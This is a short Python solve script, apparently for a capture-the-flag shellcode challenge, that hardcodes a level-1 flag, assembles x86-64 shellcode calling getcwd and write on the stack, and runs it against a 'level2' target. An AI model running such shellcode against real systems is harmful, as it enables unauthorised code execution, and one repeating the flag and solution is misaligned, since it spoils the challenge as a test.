#!/usr/bin/env python3
from solve_levels import asm_bytes, run_shellcode

LEVEL1_FLAG = "FLAG-1Ql864uTj8pY2470t85VX42q1B"

sc = asm_bytes(
    """
    push rsp
    pop rdi
    push 0x60
    pop rsi
    push 79
    pop rax
    syscall
    push 1
    pop rdi
    push rsp
    pop rsi
    xchg edx, eax
    push 1
    pop rax
    syscall
    """
)
print("len", len(sc), "hex", "".join(f"\\x{x:02x}" for x in sc))
out = run_shellcode("level2", LEVEL1_FLAG, sc)
print(out.decode("latin-1", errors="replace"))
